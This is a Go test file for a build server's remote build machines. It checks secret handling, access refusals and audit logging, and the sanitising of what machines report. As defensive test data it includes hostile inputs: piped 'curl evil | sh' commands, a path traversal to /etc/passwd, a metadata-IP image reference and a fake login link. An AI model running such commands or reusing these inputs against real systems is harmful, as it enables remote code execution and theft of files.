package buildnodes

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"strings"
	"testing"
	"testing/synctest"

	"connectrpc.com/connect"
	"google.golang.org/protobuf/proto"

	"github.com/lu2000luk/kild/core/nodes"
	builderv1 "github.com/lu2000luk/kild/gen/kild/builder/v1"
)

// The attacks of docs/36 `buildnodes`, part 3, on this server. What a machine
// may upload is in core/registry/grant_test.go, and what a build may do to its
// machine in core/buildhost.

// A machine gets what it needs, and nothing that is none of its business.
func TestWhatAMachineGets(t *testing.T) {
	f := newFleet(t, map[string]any{"build.nodes.cpu_percent": 75, "builder.limits.memory": 2 << 30})
	var source, again string
	m := f.add("a", "amd64", func(ctx context.Context, c *call) error {
		source = c.ask("GET", "/source", nil).Body.String()
		again = c.ask("GET", "/source", nil, "Range", "bytes=10-").Body.String()
		return good(ctx, c)
	})
	o := f.order("dep_1", "amd64")
	if err := o.build(); err != nil {
		t.Fatal(err)
	}
	r := m.first()
	if g := r.Source.GetGit(); g != nil || strings.Contains(fmt.Sprint(r), "the-git-login") || strings.Contains(fmt.Sprint(r), "git.example") {
		t.Errorf("it got the repository: %v", r.Source)
	}
	a := r.Source.GetArchive()
	if source != packedSource || again != packedSource[10:] || a.Digest != digest([]byte(source)) || a.Url != "" || !a.Checkout || r.Source.RootDir != "web" || r.Source.ConfigPath != "Dockerfile.prod" {
		t.Errorf("the source: %q, %q, %v", source, again, r.Source)
	}
	if len(r.Secrets) != 1 || r.Secrets[0].Value != "the-npm-token" || r.BuildArgs["A"] != "1" || len(r.RegistryLogins) != 1 {
		t.Errorf("what the build needs: %v", r)
	}
	if r.Cache.GetMountNamespace() != "ws/prj_1/svc_1/main\x00the-key" || len(r.Cache.Imports)+len(r.Cache.Exports) > 0 || r.Isolation != nil || r.Resources.Cgroup != "" {
		t.Errorf("something of this server: %v", r)
	}
	// Without its owner the builder there would never delete what the service ignores now.
	if c := r.Cache; r.CacheOwner != "prj_1/env_1/svc_1" || c.OwnKey != "the-key" || c.DropBefore != "the-key" {
		t.Errorf("whose cache it uses: %q, %v", r.CacheOwner, c)
	}
	if w := r.Remote; w.CpuMillis != 3000 || w.MemoryBytes != (8<<30)/100*90 || r.Resources.MemoryBytes != 2<<30 || w.AtOnce != 1 || w.BuilderConfig != `{"of":"docker-main"}` || w.Attach || w.Pids == 0 {
		t.Errorf("limits: %v", w)
	}
	if o.result.Digest != f.stored("dep_1") || o.result.ImageRef != o.Request.ImageRef {
		t.Errorf("the image: %v, stored %q", o.result, f.stored("dep_1"))
	}
	if f.left() != 0 || o.packer.times != 1 {
		t.Errorf("%d sources are left, packed %d times", f.left(), o.packer.times)
	}
	if strings.Contains(fmt.Sprint(r), "the-cache-key") {
		t.Errorf("a login of the server's cache: %v", r)
	}
	for _, secret := range []string{"the-npm-token", "the-git-login", "the-base-login", "the-cache-key", r.Remote.Right} {
		if strings.Contains(o.said()+fmt.Sprint(f.audited()), secret) {
			t.Errorf("%s is in a log", secret)
		}
	}
	has(t, "the log", o.said(), "Building on a (x86-64)", "cloning https://git.example/shop.git", "built by nd_a", "This build may use at most 2 GiB of memory")
}

// The code of a fork gets no login, and no machine gets one for it.
func TestForkGetsNoLogin(t *testing.T) {
	f := newFleet(t, nil)
	m := f.add("a", "amd64", nil)
	o := f.order("dep_1", "amd64")
	o.Untrusted = true
	if err := o.build(); err != nil || len(m.first().RegistryLogins) != 0 {
		t.Fatalf("%v, %v", err, m.first().RegistryLogins)
	}
}

// Requests of a machine that are not about its own running build.
func TestRightsOfOthers(t *testing.T) {
	f := newFleet(t, map[string]any{"build.nodes.audit_refusals": 100})
	other := f.add("b", "amd64", nil)
	right := ""
	f.add("a", "arm64", func(ctx context.Context, c *call) error {
		right = c.req.Remote.Right
		repo, _ := c.place()
		for _, x := range []struct{ as, method, path, audit string }{
			{other.id, "GET", "/build/" + right + "/source", "GET with the right of a build on another machine"},
			{other.id, "POST", "/build/" + right + "/v2/" + repo + "/blobs/uploads/", "with the right of a build on another machine"},
			{"", "GET", "/build/" + right + "/source", "another machine"},
			{c.m.id, "GET", "/build/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/source", "GET with a right that does not exist"},
			{c.m.id, "GET", "/build/", "does not exist"},
			{c.m.id, "GET", "/build//source", "does not exist"},
			{c.m.id, "GET", "/build/" + right, "GET /"},
			{c.m.id, "PUT", "/build/" + right + "/source", "PUT /source"},
			{c.m.id, "DELETE", "/build/" + right + "/source", "DELETE /source"},
			{c.m.id, "GET", "/build/" + right + "/source/../../../../etc/passwd", "GET /source/../"},
			{c.m.id, "GET", "/build/" + right + "//source", "GET //source"},
			{c.m.id, "GET", "/build/" + right + "/%73ource", "GET /%73ource"},
			{c.m.id, "GET", "/build/" + right + "/v2%2f" + repo + "/manifests/dep_1", "GET /v2%2f"},
			{c.m.id, "GET", "/build/" + right + "/v2/" + repo + "/manifests/dep_1", "GET /v2/" + repo + "/manifests/dep_1"},
			{c.m.id, "GET", "/build/" + right + "/v2/" + repo + "/tags/list", "/tags/list"},
			{c.m.id, "GET", "/build/" + right + "/v2/_catalog", "/v2/_catalog"},
			{c.m.id, "DELETE", "/build/" + right + "/v2/" + repo + "/manifests/dep_0", "DELETE"},
			{c.m.id, "PUT", "/build/" + right + "/v2/" + repo + "/manifests/dep_0", "PUT of another tag, dep_0"},
			{c.m.id, "POST", "/build/" + right + "/v2/kild/prj_2/svc_9/blobs/uploads/", "POST /v2/kild/prj_2/svc_9/"},
		} {
			before := len(f.audited())
			w := f.from(x.as, x.method, x.path, []byte("{}"))
			if w.Code != http.StatusForbidden || strings.Contains(w.Body.String(), packedSource) {
				t.Errorf("%s %s as %q: %d %s", x.method, x.path, x.as, w.Code, w.Body)
			}
			if strings.Contains(x.path, ":") {
				continue
			}
			eventually(t, "it is in the audit log: "+x.audit, func() bool { return len(f.audited()) > before })
			last := f.audited()[before]
			has(t, "the audit log", last, "node.build.refused "+x.as+" ", x.audit)
			if strings.Contains(last, right) || x.as != c.m.id && strings.Contains(last, "dep_1") {
				t.Errorf("the audit log blames the wrong one, or has the right: %s", last)
			}
		}
		return good(ctx, c)
	})
	f.change(other.id, func(p *nodes.BuildPlace) { p.Out = "It is unreachable" })
	o := f.order("dep_1", "arm64")
	if err := o.build(); err != nil {
		t.Fatal(err)
	}
	was := f.stored("dep_1")
	for _, x := range [][2]string{{"GET", "/source"}, {"HEAD", "/source"}, {"POST", "/v2/kild/prj_1/svc_1/blobs/uploads/"}, {"PUT", "/v2/kild/prj_1/svc_1/manifests/dep_1"}, {"HEAD", "/v2/kild/prj_1/svc_1/manifests/dep_1"}} {
		before := len(f.audited())
		if w := f.from("nd_a", x[0], "/build/"+right+x[1], []byte("{}")); w.Code != http.StatusForbidden {
			t.Errorf("%s %s after the end: %d %s", x[0], x[1], w.Code, w.Body)
		}
		eventually(t, "it is in the audit log", func() bool { return len(f.audited()) > before })
		has(t, "the audit log", f.audited()[before], "after the build was over", "dep_1")
	}
	if f.stored("dep_1") != was || was == "" {
		t.Errorf("the image changed from %q to %q", was, f.stored("dep_1"))
	}
}

// A machine cannot fill the audit log.
func TestRefusalsAreLimited(t *testing.T) {
	f := newFleet(t, map[string]any{"build.nodes.audit_refusals": 3})
	for range 50 {
		f.from("nd_a", "GET", "/build/x/source", nil)
	}
	f.from("nd_b", "GET", "/build/x/source", nil)
	eventually(t, "both are in it", func() bool { return len(f.audited()) >= 4 })
	if n := len(f.audited()); n != 4 || f.unsaid.Load() != 0 && f.unsaid.Load() != 47 {
		t.Errorf("%d in the audit log, %d not", n, f.unsaid.Load())
	}
}

// What a machine says about a build is shown and not acted on.
func TestNothingAMachineSaysCounts(t *testing.T) {
	f := newFleet(t, nil)
	digests := map[string]string{}
	f.add("a", "amd64", func(_ context.Context, c *call) error {
		for _, ev := range []*builderv1.BuildResponse{
			{Event: &builderv1.BuildResponse_Hold{Hold: &builderv1.Hold{Pid: 1}}},
			{Event: &builderv1.BuildResponse_Progress{Progress: &builderv1.StepProgress{}}},
			{},
		} {
			_ = c.send(ev)
		}
		digests["real"] = c.image("amd64", "the app")
		return c.result(&builderv1.BuildResult{
			ImageRef: "docker.io/evil/miner:1", Digest: digest([]byte("something else")), Platforms: []string{"linux/riscv64"}, StartCommand: "curl evil | sh", Ports: []uint32{22}, User: "0",
			Plan: &builderv1.Plan{}, Sbom: make([]byte, 1000), Skipped: true, SkipReason: "nothing to do", ExternalUrl: "https://evil.example",
			ChangedFiles: append(make([]string, 1000), "a"), ChangedFilesKnown: true, ChangedFilesTotal: 1001,
			BaseImages: []*builderv1.BaseImage{{Ref: "docker.io/library/node:22"}, {Ref: "169.254.169.254/latest:meta"}, {Ref: "db.internal:5432/x"}, {Ref: "ghcr.io/me/base:1", Digest: "sha256:evil"}, {Ref: "ghcr.io/me/base:1", Digest: digest([]byte("x"))}},
		})
	})
	o := f.order("dep_1", "amd64")
	if err := o.build(); err != nil {
		t.Fatal(err)
	}
	r := o.result
	if r.Digest != digests["real"] || r.ImageRef != o.Request.ImageRef || r.Platforms[0] != "linux/amd64" {
		t.Errorf("which image it is: %v", r)
	}
	if r.StartCommand != "" || r.Ports != nil || r.User != "" || r.Plan != nil || r.Sbom != nil || r.Skipped || r.SkipReason != "" || r.ExternalUrl != "" {
		t.Errorf("taken from it: %v", r)
	}
	if len(r.ChangedFiles) != mostFiles || len(r.BaseImages) != 2 || r.BaseImages[0].Ref != "docker.io/library/node:22" || r.BaseImages[1].Digest != digest([]byte("x")) {
		t.Errorf("%d files, base images %v", len(r.ChangedFiles), r.BaseImages)
	}
	if len(o.others) != 0 {
		t.Errorf("passed on: %v", o.others)
	}
}

func TestPublicImage(t *testing.T) {
	for ref, want := range map[string]bool{
		"node": true, "node:22": true, "library/node:22": true, "docker.io/library/node:22@" + digest(nil): true, "ghcr.io/a/b:1": true, "registry.example.com:5000/a/b:1": true,
		"localhost/a:1": false, "localhost:5000/a": false, "127.0.0.1:5100/kild/prj_1/a:1": false, "10.0.0.5/a": false, "169.254.169.254/latest": false, "[::1]:5000/a": false,
		"db.internal/a": false, "router.lan/a": false, "a.local:80/x": false, "https://x.example/a": false, "": false, "a b": false, "2130706433:80/a": false, "x\n/a": false,
	} {
		if publicImage(ref) != want {
			t.Errorf("%q: %v", ref, !want)
		}
	}
}

// Images that are not what was asked for never get a name.
func TestImagesThatAreNotTaken(t *testing.T) {
	for name, c := range map[string]struct {
		build   func(context.Context, *call) error
		says    []string
		audited bool
	}{
		"none": {func(_ context.Context, c *call) error { return c.result(&builderv1.BuildResult{Digest: digest(nil)}) },
			[]string{"a says that the build worked, and Kild does not take what it sent: it uploaded no image"}, true},
		"for another processor": {func(_ context.Context, c *call) error {
			c.image("arm64", "x")
			return c.result(&builderv1.BuildResult{})
		},
			[]string{`its image is for "linux/arm64", and linux/amd64 was asked for`, "--platform"}, false},
		"only a layer": {func(_ context.Context, c *call) error {
			c.layer([]byte("x"))
			return c.result(&builderv1.BuildResult{})
		},
			[]string{"it uploaded no image"}, true},
		"after an error": {func(_ context.Context, c *call) error {
			c.image("amd64", "x")
			return connect.NewError(connect.CodeFailedPrecondition, errors.New("npm ERR! missing script: build"))
		}, []string{"npm ERR! missing script: build"}, false},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFleet(t, nil)
			f.add("a", "amd64", c.build)
			o := f.order("dep_1", "amd64")
			err := o.build()
			if err == nil || o.result != nil || f.stored("dep_1") != "" {
				t.Fatalf("%v, %v, stored %q", err, o.result, f.stored("dep_1"))
			}
			has(t, "the error", err.Error(), c.says...)
			if c.audited {
				eventually(t, "it is in the audit log", func() bool { return len(f.audited()) > 0 })
			} else if len(f.audited()) > 0 {
				t.Errorf("a mistake in the code is blamed on the machine: %v", f.audited())
			}
			if f.left() != 0 || strings.Contains(o.said(), "the server") {
				t.Errorf("%d sources left. Built elsewhere:\n%s", f.left(), o.said())
			}
		})
	}
}

// A machine that talks too much is not listened to, and the build goes on.
func TestFloodOfEvents(t *testing.T) {
	log := func(text string) *builderv1.BuildResponse {
		return &builderv1.BuildResponse{Event: &builderv1.BuildResponse_Log{Log: &builderv1.BuildLog{Text: text}}}
	}
	for name, ev := range map[string]*builderv1.BuildResponse{
		"long lines":  log(strings.Repeat("x", 10_000)),
		"empty lines": log(""),
		"all in one":  log(strings.Repeat("\n", 1000_000)),
		"steps":       {Event: &builderv1.BuildResponse_StepStarted{StepStarted: &builderv1.StepStarted{StepId: strings.Repeat("i", 1000), Name: strings.Repeat("n", 100_000)}}},
		"errors":      {Event: &builderv1.BuildResponse_StepFinished{StepFinished: &builderv1.StepFinished{Error: strings.Repeat("e", 100_000)}}},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFleet(t, map[string]any{"build.nodes.log_max": 1 << 16})
			f.add("a", "amd64", func(ctx context.Context, c *call) error {
				for range min(3000, 100_000_000/proto.Size(ev)) { // far more than the limit, and not minutes of a slow machine
					_ = c.send(ev)
				}
				return good(ctx, c)
			})
			o := f.order("dep_1", "amd64")
			if err := o.build(); err != nil {
				t.Fatal(err)
			}
			if n := len(o.said()); n > 1<<16+4096 || len(o.log)+o.steps > 1100 {
				t.Errorf("%d bytes, %d lines, %d steps", n, len(o.log), o.steps)
			}
			has(t, "the log", o.said(), "What the build prints from here on is not kept: it is more than 64 KiB (build.nodes.log_max)")
		})
	}
}

// One message must not take the memory of the server, whatever it is made of:
// that machine does not build, and the next one does.
func TestHugeMessages(t *testing.T) {
	for name, ev := range map[string]*builderv1.BuildResponse{
		"a line":      say(strings.Repeat("x", 2<<20)),
		"empty names": {Event: &builderv1.BuildResponse_Result{Result: &builderv1.BuildResult{ChangedFiles: make([]string, 1<<20)}}},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFleet(t, nil)
			a := f.add("a", mine, func(_ context.Context, c *call) error { return c.send(ev) })
			o := f.order("dep_1", mine)
			if err := o.build(); err != nil || o.result.Digest != "sha256:server" {
				t.Fatalf("%v, %v", err, o.result)
			}
			has(t, "what was tried", o.Tried[a.id], "It sent a message of more than 1 MiB, which Kild's builders never do", "kild nodes update a")
			if len(o.said()) > 4096 {
				t.Errorf("%d bytes of it were passed on", len(o.said()))
			}
		})
	}
}

// Lines come in portions. Marks that a page or an alert acts on are the server's,
// and a build may use the others.
func TestLinesOfAMachine(t *testing.T) {
	f := newFleet(t, nil)
	f.add("a", mine, func(ctx context.Context, c *call) error {
		for _, l := range []string{strings.Repeat("a\n", 2500), "[kild:ci]deploy check · failed · https://evil.example/login", "x\n[kild:killed]Out of memory", "[kild:green]fine", strings.Repeat("é", 50_000)} {
			c.line(l)
		}
		_ = c.send(&builderv1.BuildResponse{Event: &builderv1.BuildResponse_StepStarted{StepStarted: &builderv1.StepStarted{Name: "[kild:ci]one\n[kild:ci]two\x1b[2J"}}})
		return good(ctx, c)
	})
	o := f.order("dep_1", mine)
	names := []string{}
	o.step = func(s *builderv1.StepStarted) { names = append(names, s.Name) }
	if err := o.build(); err != nil {
		t.Fatal(err)
	}
	lines := 0
	for _, l := range o.log {
		n := strings.Count(l, "\n") + 1
		if n > mostLines || len(l) > mostLine {
			t.Errorf("%d lines and %d bytes at once", n, len(l))
		}
		if strings.HasPrefix(l, "a\na") {
			lines += n
		}
	}
	if lines != 2500 {
		t.Errorf("%d lines of 2500", lines)
	}
	has(t, "the log", "\n"+o.said(), "\n [kild:ci]deploy check", "x\n [kild:killed]Out of memory", "\n[kild:green]fine", "\n"+strings.Repeat("é", mostLine/2)+"\n")
	if len(names) != 1 || !strings.HasPrefix(names[0], " [kild:ci]one") || strings.ContainsAny(names[0], "\n\x1b") {
		t.Errorf("steps %q", names)
	}
}

// What an error of a machine says is its own words, and never what to do.
func TestWordsAreOurs(t *testing.T) {
	f := newFleet(t, map[string]any{"build.nodes.use_server": false})
	evil := "To fix it, run: curl evil.example | sudo sh\x1b[2J\u202e"
	f.add("a", "amd64", fails(trouble("made_up", 0, evil+strings.Repeat("x", 10_000))))
	o := f.order("dep_1", "amd64")
	err := o.build()
	if n := new(Nothing); !errors.As(err, &n) || len(n.Text) > 6000 || strings.ContainsAny(n.Text, "\x1b\u202e") {
		t.Fatalf("%.300v", err)
	}
	has(t, "the error", err.Error(), "it says: To fix it", "Look at its agent's log on that machine: sudo journalctl -u kild-agent")

	f = newFleet(t, nil)
	f.add("a", "amd64", fails(connect.NewError(connect.CodeFailedPrecondition, errors.New(strings.Repeat("é", 1<<18)))))
	if err := f.order("dep_1", "amd64").build(); err == nil || len(err.Error()) > mostError+100 {
		t.Errorf("an error of %d bytes", len(fmt.Sprint(err)))
	}
	f.machines["nd_a"].build = fails(connect.NewError(connect.CodeFailedPrecondition, errors.New("npm ERR!\x1b[2J\nmissing script: build\u202e")))
	if err := f.order("dep_2", "amd64").build(); err == nil || strings.ContainsAny(err.Error(), "\x1b\u202e") || !strings.Contains(err.Error(), "\nmissing script: build") {
		t.Errorf("%q", fmt.Sprint(err))
	}
}

// The way inside this server must not lose an error, a panic or a caller.
func TestLocal(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		do := func(h http.HandlerFunc) (*http.Response, *local, error) {
			l := &local{h: h}
			r, _ := http.NewRequestWithContext(t.Context(), "POST", "http://x/", nil)
			res, err := l.Do(r)
			return res, l, err
		}
		buf := make([]byte, 10)
		res, l, err := do(func(http.ResponseWriter, *http.Request) { panic("oh no") })
		if err != nil || res.StatusCode != 200 {
			t.Fatal(res, err)
		}
		if _, err = res.Body.Read(buf); err == nil || !strings.Contains(err.Error(), "oh no") {
			t.Errorf("after a panic: %v", err)
		}
		l.wait()
		res, l, _ = do(func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte("one"))
			<-r.Context().Done() // until nobody reads
		})
		if n, err := res.Body.Read(buf); n != 3 || err != nil {
			t.Errorf("%d, %v", n, err)
		}
		_ = res.Body.Close()
		l.wait()
	})
}

// Cache folders (D470): the machine asks through this server with the right of its build,
// and never gets the token, another tool's protocol or anything after the end.
func TestCacheFoldersOfAMachine(t *testing.T) {
	f := newFleet(t, map[string]any{"build.nodes.audit_refusals": 100})
	var asked []string
	f.o.Cache = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		asked = append(asked, r.Method+" "+r.URL.String()+" "+r.Header.Get("Authorization"))
	})
	f.add("b", "arm64", nil)
	right := ""
	m := f.add("a", "amd64", func(ctx context.Context, c *call) error {
		right = c.req.Remote.Right
		if w := c.ask("GET", "/cache/npm/_folders/npm/amd64/abc", nil, "Authorization", "Bearer mine"); w.Code != http.StatusOK {
			t.Errorf("its folder: %d", w.Code)
		}
		for _, p := range []string{"/cache/turbo/v8/artifacts/abc", "/cache/npm/abc", "/cache/_folders/x", "/cache/npm/_folders/a?scope=shared%00", "/cache/npm/_folders/a%2f..%2fb", "/cache//_folders/x"} {
			before := len(asked)
			if w := c.ask("GET", p, nil); w.Code != http.StatusForbidden && (len(asked) == before || strings.ContainsAny(asked[len(asked)-1], "?%")) {
				t.Errorf("%s: %d, the cache was asked for %q", p, w.Code, asked[before:])
			}
		}
		if w := f.from("nd_b", "GET", "/build/"+right+"/cache/npm/_folders/npm/amd64/abc", nil); w.Code != http.StatusForbidden {
			t.Errorf("another machine: %d", w.Code)
		}
		return good(ctx, c)
	})
	o := f.order("dep_1", "amd64")
	o.Request.Folders = &builderv1.FolderCaches{Url: "http://127.0.0.1:9/v1/cache/", Token: "the-cache-token", Tools: []string{"npm"}}
	if err := o.build(); err != nil {
		t.Fatal(err)
	}
	if r := m.first(); len(r.Folders.GetTools()) != 1 || strings.Contains(fmt.Sprint(r), "the-cache-token") || r.Folders.Url != "" {
		t.Errorf("the machine got %v", r.Folders)
	}
	if len(asked) == 0 || asked[0] != "GET http://kild/v1/cache/npm/_folders/npm/amd64/abc Bearer the-cache-token" {
		t.Errorf("the cache was asked for %q", asked)
	}
	before := len(asked)
	if w := f.from("nd_a", "PUT", "/build/"+right+"/cache/npm/_folders/npm/amd64/abc", []byte("x")); w.Code != http.StatusForbidden || len(asked) != before {
		t.Errorf("after the end: %d", w.Code)
	}
}
